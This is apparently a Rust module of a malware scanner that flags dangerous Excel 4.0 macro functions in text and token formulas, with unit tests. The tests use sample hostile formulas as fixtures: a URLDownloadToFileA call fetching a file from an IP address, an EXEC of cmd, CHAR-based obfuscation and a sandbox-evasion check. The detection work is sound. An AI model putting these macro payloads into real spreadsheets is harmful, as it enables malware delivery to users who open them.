//! Looks at what Excel 4.0 macros do.
//!
//! An Excel 4.0 macro is a sheet of formulas that are run from top to bottom. In the newer
//! files the formulas are text. In the older files a formula is a row of tokens, in which
//! the functions are numbers. In both, the functions that start programs, call Windows
//! libraries, write files, build formulas while running or ask about the system are noted.

use crate::document::DocumentFeatures;
use regex::Regex;
use std::sync::OnceLock;

/// The functions that are noted, with their numbers in the older files.
const FUNCTIONS: &[(u16, &str)] = &[
    (110, "EXEC"),
    (150, "CALL"),
    (149, "REGISTER"),
    (267, "REGISTER.ID"),
    (132, "FOPEN"),
    (137, "FWRITELN"),
    (138, "FWRITE"),
    // Commands have the highest bit set
    (0x8060, "FORMULA"),
    (0x8061, "FORMULA.FILL"),
    (0x8062, "FORMULA.ARRAY"),
    (187, "GET.WINDOW"),
    (111, "CHAR"),
    (186, "GET.WORKSPACE"),
    (185, "GET.CELL"),
    (188, "GET.DOCUMENT"),
];

/// Notes what the functions of one formula say. `shown` is the formula as it is reported.
fn noted(features: &mut DocumentFeatures, place: &str, functions: &[String], shown: &str) {
    let has = |names: &[&str]| functions.iter().any(|name| names.contains(&name.as_str()));
    let evidence = format!("{place}: {shown}");
    if has(&["EXEC", "CALL", "REGISTER", "REGISTER.ID"]) {
        features.found(
            "xlm_runs_program",
            "An Excel 4.0 macro runs a program or calls a function of a Windows library",
            6,
            &evidence,
        );
    }
    if has(&["FOPEN", "FWRITE", "FWRITELN"]) {
        features.found(
            "xlm_writes_file",
            "An Excel 4.0 macro writes a file",
            2,
            &evidence,
        );
    }
    let characters = functions.iter().filter(|name| *name == "CHAR").count();
    if has(&["FORMULA", "FORMULA.FILL", "FORMULA.ARRAY"]) || characters >= 3 {
        features.found(
            "xlm_obfuscation",
            "An Excel 4.0 macro builds its formulas or its text while it runs, which hides what it does",
            2,
            &evidence,
        );
    }
    if has(&["GET.WORKSPACE", "GET.CELL", "GET.DOCUMENT", "GET.WINDOW"]) {
        features.found(
            "xlm_checks_environment",
            "An Excel 4.0 macro asks about the system it runs on, as macros do to hide from analysis",
            2,
            &evidence,
        );
    }
}

/// Looks at a formula that is written as text, as in the newer files.
pub fn text_formula(features: &mut DocumentFeatures, place: &str, formula: &str) {
    static NAMES: OnceLock<Regex> = OnceLock::new();
    let names = NAMES.get_or_init(|| {
        Regex::new(r"(?i-u)\b(EXEC|CALL|REGISTER(?:\.ID)?|FOPEN|FWRITE(?:LN)?|FORMULA(?:\.FILL|\.ARRAY)?|CHAR|GET\.(?:WORKSPACE|CELL|DOCUMENT|WINDOW))\s*\(")
            .expect("a fixed pattern")
    });
    let functions: Vec<String> = names
        .captures_iter(formula)
        .map(|found| found[1].to_ascii_uppercase())
        .collect();
    if !functions.is_empty() {
        noted(features, place, &functions, formula.trim());
    }
    features.text.push_str(formula);
    features.text.push('\n');
}

/// Looks at a formula that is a row of tokens, as in the older files.
pub fn token_formula(features: &mut DocumentFeatures, place: &str, tokens: &[u8]) {
    let mut functions = Vec::new();
    let mut texts = Vec::new();
    let u16_at = |at: usize| {
        tokens
            .get(at..at + 2)
            .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
    };
    let mut at = 0;
    while let Some(&token) = tokens.get(at) {
        at += 1;
        // The tokens from 0x40 on are those from 0x20 on with another kind of result
        let token = match token {
            0x40..=0x7f => token & 0x1f | 0x20,
            token => token,
        };
        let size = match token {
            0x01 | 0x02 => 4,
            0x03..=0x16 => 0,
            0x17 => {
                // Text: its length, whether it has two bytes a character, the characters
                let (Some(&count), Some(&flags)) = (tokens.get(at), tokens.get(at + 1)) else {
                    break;
                };
                let length = count as usize * if flags & 1 != 0 { 2 } else { 1 };
                let Some(bytes) = tokens.get(at + 2..at + 2 + length) else {
                    break;
                };
                texts.push(match flags & 1 != 0 {
                    true => {
                        let units: Vec<u16> = bytes
                            .chunks_exact(2)
                            .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
                            .collect();
                        String::from_utf16_lossy(&units)
                    }
                    false => bytes.iter().map(|&byte| byte as char).collect(),
                });
                2 + length
            }
            0x19 => match (tokens.get(at), u16_at(at + 1)) {
                (Some(flags), Some(count)) if flags & 0x04 != 0 => 3 + (count as usize + 1) * 2,
                _ => 3,
            },
            0x1c | 0x1d => 1,
            0x1e => 2,
            0x1f => 8,
            0x20 => 7,
            0x21 => {
                functions.extend(u16_at(at));
                2
            }
            0x22 => {
                functions.extend(u16_at(at + 1));
                3
            }
            0x23 | 0x24 | 0x2a | 0x2c => 4,
            0x25 | 0x2b | 0x2d => 8,
            0x26..=0x28 | 0x39 | 0x3a | 0x3c => 6,
            0x29 => 2,
            0x3b | 0x3d => 10,
            _ => break, // a token that is not known: what follows cannot be told
        };
        at += size;
    }
    noted_tokens(features, place, &functions, texts);
}

/// Notes what the functions and the texts of a formula of tokens say.
pub fn noted_tokens(
    features: &mut DocumentFeatures,
    place: &str,
    functions: &[u16],
    texts: Vec<String>,
) {
    let names: Vec<String> = functions
        .iter()
        .filter_map(|number| FUNCTIONS.iter().find(|known| known.0 == *number))
        .map(|known| known.1.to_string())
        .collect();
    if !names.is_empty() {
        let mut different = names.clone();
        different.dedup();
        let shown = match texts.is_empty() {
            true => different.join(", "),
            false => format!("{} with \"{}\"", different.join(", "), texts.join("\", \"")),
        };
        noted(features, place, &names, &shown);
    }
    for text in texts {
        features.text.push_str(&text);
        features.text.push('\n');
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ids(features: &DocumentFeatures) -> Vec<&str> {
        features
            .indicators
            .iter()
            .map(|indicator| indicator.id.as_str())
            .collect()
    }

    #[test]
    fn formulas_as_text_are_searched() {
        let mut features = DocumentFeatures::default();
        text_formula(&mut features, "A1", "EXEC(\"cmd /c calc\")");
        text_formula(&mut features, "A2", "call(\"urlmon\",\"URLDownloadToFileA\",\"JJCCJJ\",0,\"http://198.51.100.7/a\",\"c:\\a\",0,0)");
        text_formula(
            &mut features,
            "A3",
            "FORMULA.FILL(CHAR(61)&CHAR(69)&CHAR(88), B1)",
        );
        text_formula(
            &mut features,
            "A4",
            "IF(GET.WORKSPACE(13)<770, CLOSE(FALSE),)",
        );
        text_formula(
            &mut features,
            "A5",
            "FWRITELN(FOPEN(\"c:\\a.vbs\", 3), \"x\")",
        );
        // Harmless, and names inside other names
        text_formula(&mut features, "A6", "SUM(B1:B5)+RECALL(1)+EXECUTE.ME()");
        text_formula(&mut features, "A7", "HALT()");
        assert_eq!(
            ids(&features),
            [
                "xlm_runs_program",
                "xlm_obfuscation",
                "xlm_checks_environment",
                "xlm_writes_file"
            ]
        );
        assert_eq!(features.indicators[0].count, 2);
        assert_eq!(
            features.indicators[0].evidence[0],
            "A1: EXEC(\"cmd /c calc\")"
        );
        assert!(features.text.contains("http://198.51.100.7/a"));
    }

    #[test]
    fn formulas_as_tokens_are_read() {
        // EXEC("cmd /c calc")
        let mut tokens = vec![0x17, 11, 0];
        tokens.extend(b"cmd /c calc");
        tokens.extend([0x42, 1, 110, 0]);
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "Macro1 R1C1", &tokens);
        assert_eq!(ids(&features), ["xlm_runs_program"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["Macro1 R1C1: EXEC with \"cmd /c calc\""]
        );
        assert!(features.text.contains("cmd /c calc"));

        // CHAR(61)&CHAR(69)&CHAR(88), with text of two bytes a character and a reference
        let mut tokens = Vec::new();
        for number in [61u8, 69, 88] {
            tokens.extend([0x1e, number, 0, 0x41, 111, 0]);
        }
        tokens.extend([0x08, 0x08, 0x17, 2, 1, b'h', 0, b'i', 0, 0x44, 1, 0, 2, 0]);
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "Macro1 R2C1", &tokens);
        assert_eq!(ids(&features), ["xlm_obfuscation"]);
        assert_eq!(
            features.indicators[0].evidence,
            ["Macro1 R2C1: CHAR with \"hi\""]
        );

        // FORMULA("=HALT()", A1) is a command, and FWRITELN a function
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "R3C1", &[0x42, 2, 0x60, 0x80]);
        token_formula(&mut features, "R4C1", &[0x42, 2, 137, 0]);
        assert_eq!(ids(&features), ["xlm_obfuscation", "xlm_writes_file"]);
        assert_eq!(features.indicators[0].evidence, ["R3C1: FORMULA"]);
        assert_eq!(features.indicators[1].evidence, ["R4C1: FWRITELN"]);

        // A harmless formula, and tokens that are cut off or not known
        let mut features = DocumentFeatures::default();
        token_formula(&mut features, "R1C1", &[0x1e, 1, 0, 0x1e, 2, 0, 0x03]);
        token_formula(&mut features, "R1C1", &[0x41, 4, 0, 0x42, 2, 0xff, 0]);
        token_formula(&mut features, "R1C1", &[0x17, 200, 0, b'a']);
        token_formula(&mut features, "R1C1", &[0x17]);
        token_formula(&mut features, "R1C1", &[0x42, 1, 110]);
        token_formula(&mut features, "R1C1", &[0xff, 0x42, 1, 110, 0]);
        token_formula(
            &mut features,
            "R1C1",
            &[0x19, 0x04, 0xff, 0xff, 0x42, 1, 110, 0],
        );
        assert_eq!(ids(&features), Vec::<&str>::new());
    }
}
